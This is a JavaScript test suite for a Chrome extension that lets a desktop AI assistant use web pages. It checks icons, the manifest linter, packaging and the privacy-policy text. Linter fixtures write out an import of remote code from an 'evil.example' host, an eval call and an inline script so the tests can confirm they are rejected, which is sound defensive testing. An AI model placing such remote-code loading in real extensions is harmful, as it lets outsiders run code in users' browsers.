// Chrome Web Store readiness: icons, permission justifications, manifest lint, packaging script, policy text.
const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const { execFileSync, spawnSync } = require('node:child_process')
const { pathToFileURL } = require('node:url')

const ROOT = path.resolve(__dirname, '..')
const EXT = path.join(ROOT, 'extension')
const LINT = path.join(EXT, 'scripts', 'lint-manifest.mjs')
const PKG = path.join(EXT, 'scripts', 'package.sh')
// The python the tests shell out to: PYTHON if set, else the usual name for the OS (Windows has python/py, not python3).
const PY = process.env.PYTHON || (process.platform === 'win32' ? 'python' : 'python3')
const HAVE_PACKAGER = spawnSync('bash', ['-c', 'python3 -c 0'], { stdio: 'ignore' }).status === 0

function png(w, h) { // minimal valid PNG header with chosen size
    const b = Buffer.alloc(33)
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]).copy(b, 0)
    b.writeUInt32BE(13, 8); b.write('IHDR', 12, 'ascii'); b.writeUInt32BE(w, 16); b.writeUInt32BE(h, 20)
    return b
}
function mkExt(manifest, { justifications, files = {}, iconSizes } = {}) {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nimbus-ext-'))
    const write = (rel, data) => { fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true }); fs.writeFileSync(path.join(dir, rel), data) }
    write('manifest.json', JSON.stringify(manifest))
    write('background.js', 'export {}\n')
    for (const s of iconSizes || [16, 32, 48, 128]) write(`icons/icon${s}.png`, png(s, s))
    write('store/permissions.json', JSON.stringify(justifications || {
        permissions: { scripting: 'Injects the bundled page reader into the tab the user is controlling.', alarms: 'Wakes the service worker so the local connection is not lost.' },
        host_permissions: { '<all_urls>': 'The user may ask the assistant to work on any site; gated per site by the user.' },
        remote_code: 'No. All code is bundled.' }))
    for (const [k, v] of Object.entries(files)) write(k, v)
    return dir
}
const icons = { 16: 'icons/icon16.png', 32: 'icons/icon32.png', 48: 'icons/icon48.png', 128: 'icons/icon128.png' }
const good = () => ({ manifest_version: 3, name: 'Nimbus Hands', version: '1.0.0', description: 'Lets the Nimbus desktop assistant use the page.',
    minimum_chrome_version: '116', permissions: ['scripting', 'alarms'], host_permissions: ['<all_urls>'],
    background: { service_worker: 'background.js', type: 'module' }, icons, action: { default_icon: icons } })

;(async () => {
    const { lint, pngSize } = await import(pathToFileURL(LINT).href)

    // 1. shipped icons are real PNGs at exact sizes
    for (const s of [16, 32, 48, 128]) {
        const p = path.join(EXT, 'icons', `icon${s}.png`)
        assert.ok(fs.existsSync(p), `missing ${p}`)
        const sz = pngSize(fs.readFileSync(p))
        assert.deepEqual(sz, { w: s, h: s }, `icon${s} size`)
    }

    // 2. a good manifest lints clean (warnings allowed)
    let r = lint(mkExt(good()))
    assert.deepEqual(r.errors, [], r.errors.join('; '))

    // 3. unjustified permission is an error
    let m = good(); m.permissions.push('storage')
    r = lint(mkExt(m)); assert.ok(r.errors.some(e => /"storage" has no justification/.test(e)), r.errors.join('; '))

    // 4. disallowed permission is an error even when justified
    m = good(); m.permissions.push('debugger')
    r = lint(mkExt(m, { justifications: { permissions: { scripting: 'x'.repeat(50), alarms: 'x'.repeat(50), debugger: 'x'.repeat(50) }, host_permissions: { '<all_urls>': 'x'.repeat(50) }, remote_code: 'No.' } }))
    assert.ok(r.errors.some(e => /"debugger" is not allowed/.test(e)))

    // 5. wrong icon size, missing icon, manifest v2, long description, missing file
    r = lint(mkExt(good(), { files: { 'icons/icon48.png': png(40, 40) } }))
    assert.ok(r.errors.some(e => /icons\[48\] is 40x40/.test(e)))
    r = lint(mkExt(good(), { iconSizes: [16, 32, 128] })); assert.ok(r.errors.some(e => /file missing: icons\/icon48/.test(e)))
    m = good(); m.manifest_version = 2; assert.ok(lint(mkExt(m)).errors.some(e => /manifest_version/.test(e)))
    m = good(); m.description = 'd'.repeat(140); assert.ok(lint(mkExt(m)).errors.some(e => /description is 140/.test(e)))
    m = good(); m.background.service_worker = 'nope.js'; assert.ok(lint(mkExt(m)).errors.some(e => /missing file: nope\.js/.test(e)))

    // 6. remote code and loopback rules
    r = lint(mkExt(good(), { files: { 'x.js': 'const a = eval("1")' } })); assert.ok(r.errors.some(e => /x\.js: uses eval/.test(e)))
    r = lint(mkExt(good(), { files: { 'x.js': 'import("https://evil.example/a.js")' } })); assert.ok(r.errors.some(e => /imports remote code/.test(e)))
    r = lint(mkExt(good(), { files: { 'x.js': 'new WebSocket("wss://example.com/s")' } })); assert.ok(r.errors.some(e => /non-loopback WebSocket/.test(e)))
    r = lint(mkExt(good(), { files: { 'x.js': 'new WebSocket("ws://127.0.0.1:8777/hands") // eval(' } })); assert.deepEqual(r.errors, [])
    m = good(); m.content_security_policy = { extension_pages: "script-src 'self' 'unsafe-eval'" }; assert.ok(lint(mkExt(m)).errors.some(e => /unsafe-eval/.test(e)))
    r = lint(mkExt(good(), { files: { 'p.html': '<script>alert(1)</script>' } })); assert.ok(r.errors.some(e => /inline script/.test(e)))

    // 7. required-and-optional duplicate, stale justification is only a warning
    m = good(); m.optional_permissions = ['alarms']; assert.ok(lint(mkExt(m)).errors.some(e => /both required and optional/.test(e)))
    m = good(); m.permissions = ['scripting']
    r = lint(mkExt(m)); assert.deepEqual(r.errors, []); assert.ok(r.warnings.some(w => /"alarms" is stale/.test(w)))

    // 8. the CLI exit code follows the errors
    const bad = mkExt({ ...good(), manifest_version: 2 })
    assert.equal(spawnSync('node', [LINT, bad]).status, 1)
    assert.equal(spawnSync('node', [LINT, mkExt(good())]).status, 0)

    // 9. packaging: excludes tests/store/scripts, manifest at root, deterministic, refuses on lint failure
    // package.sh is a bash script that itself calls python3: skip where that pair is missing (a Windows box without Git bash + python3)
    if (!HAVE_PACKAGER) console.log('ext_store: step 9 skipped (bash + python3 not both available)')
    else {
        const pk = mkExt(good(), { files: { 'test/a.js': '1', 'scripts/s.sh': '1', 'package.json': '{}', 'README.md': 'x', 'src/b.js': 'export {}', 'src/b.test.js': '1', '.hidden': '1' } })
        const out = fs.mkdtempSync(path.join(os.tmpdir(), 'nimbus-out-'))
        // package.sh lives in the real extension; run it against the fixture by copying the scripts next to it
        fs.cpSync(path.join(EXT, 'scripts'), path.join(pk, 'scripts'), { recursive: true })
        const run = (extra = []) => execFileSync('bash', [path.join(pk, 'scripts', 'package.sh'), '--out', out, ...extra], { encoding: 'utf8' })
        const listing = run(['--list']).split('\n').filter(Boolean).sort()
        assert.deepEqual(listing, ['background.js', 'icons/icon128.png', 'icons/icon16.png', 'icons/icon32.png', 'icons/icon48.png', 'manifest.json', 'src/b.js'])
        // dev key is stripped from the packaged manifest
        fs.writeFileSync(path.join(pk, 'manifest.json'), JSON.stringify({ ...good(), key: 'MIIB' }))
        run(); const zip = path.join(out, 'nimbus-hands-1.0.0.zip'); assert.ok(fs.existsSync(zip))
        const a = fs.readFileSync(zip); run(); assert.ok(a.equals(fs.readFileSync(zip)), 'zip should be reproducible')
        const packed = execFileSync(PY, ['-I', '-c', 'import zipfile,sys;print(zipfile.ZipFile(sys.argv[1]).read("manifest.json").decode())', zip], { encoding: 'utf8' })
        assert.ok(!('key' in JSON.parse(packed)) && JSON.parse(packed).version === '1.0.0')
        const names = execFileSync(PY, ['-I', '-c', 'import zipfile,sys;print("\\n".join(zipfile.ZipFile(sys.argv[1]).namelist()))', zip], { encoding: 'utf8' })
        assert.ok(/^manifest\.json$/m.test(names) && !/store\//.test(names) && !/test\//.test(names))
        fs.writeFileSync(path.join(pk, 'manifest.json'), JSON.stringify({ ...good(), manifest_version: 2 }))
        assert.notEqual(spawnSync('bash', [path.join(pk, 'scripts', 'package.sh'), '--out', out]).status, 0)
    }

    // 10. store texts exist and state the load-bearing facts
    const read = f => fs.readFileSync(path.join(ROOT, f), 'utf8')
    const policy = read('docs/extension-privacy-policy.md')
    for (const needle of [/127\.0\.0\.1/, /loopback/i, /does not sell|do not sell/i, /Limited Use/, /AI model/, /pairing code/i, /Contact/]) assert.match(policy, needle)
    const listingTxt = read('extension/store/listing.md')
    assert.ok(/^- Summary \(max 132\): (.*)$/m.exec(listingTxt)[1].length <= 132)
    assert.ok(/^- Name \(max 75\): (.*)$/m.exec(listingTxt)[1].length <= 75)
    assert.match(read('extension/store/single-purpose.md'), /127\.0\.0\.1/)
    assert.match(read('extension/store/data-usage.md'), /Limited Use/)
    const perms = JSON.parse(read('extension/store/permissions.json'))
    for (const [k, v] of Object.entries({ ...perms.permissions, ...perms.host_permissions })) assert.ok(v.length >= 40 && v.length <= 1000, `justification ${k} length ${v.length}`)

    console.log('ext_store: ok')
})().catch(e => { console.error(e); process.exit(1) })
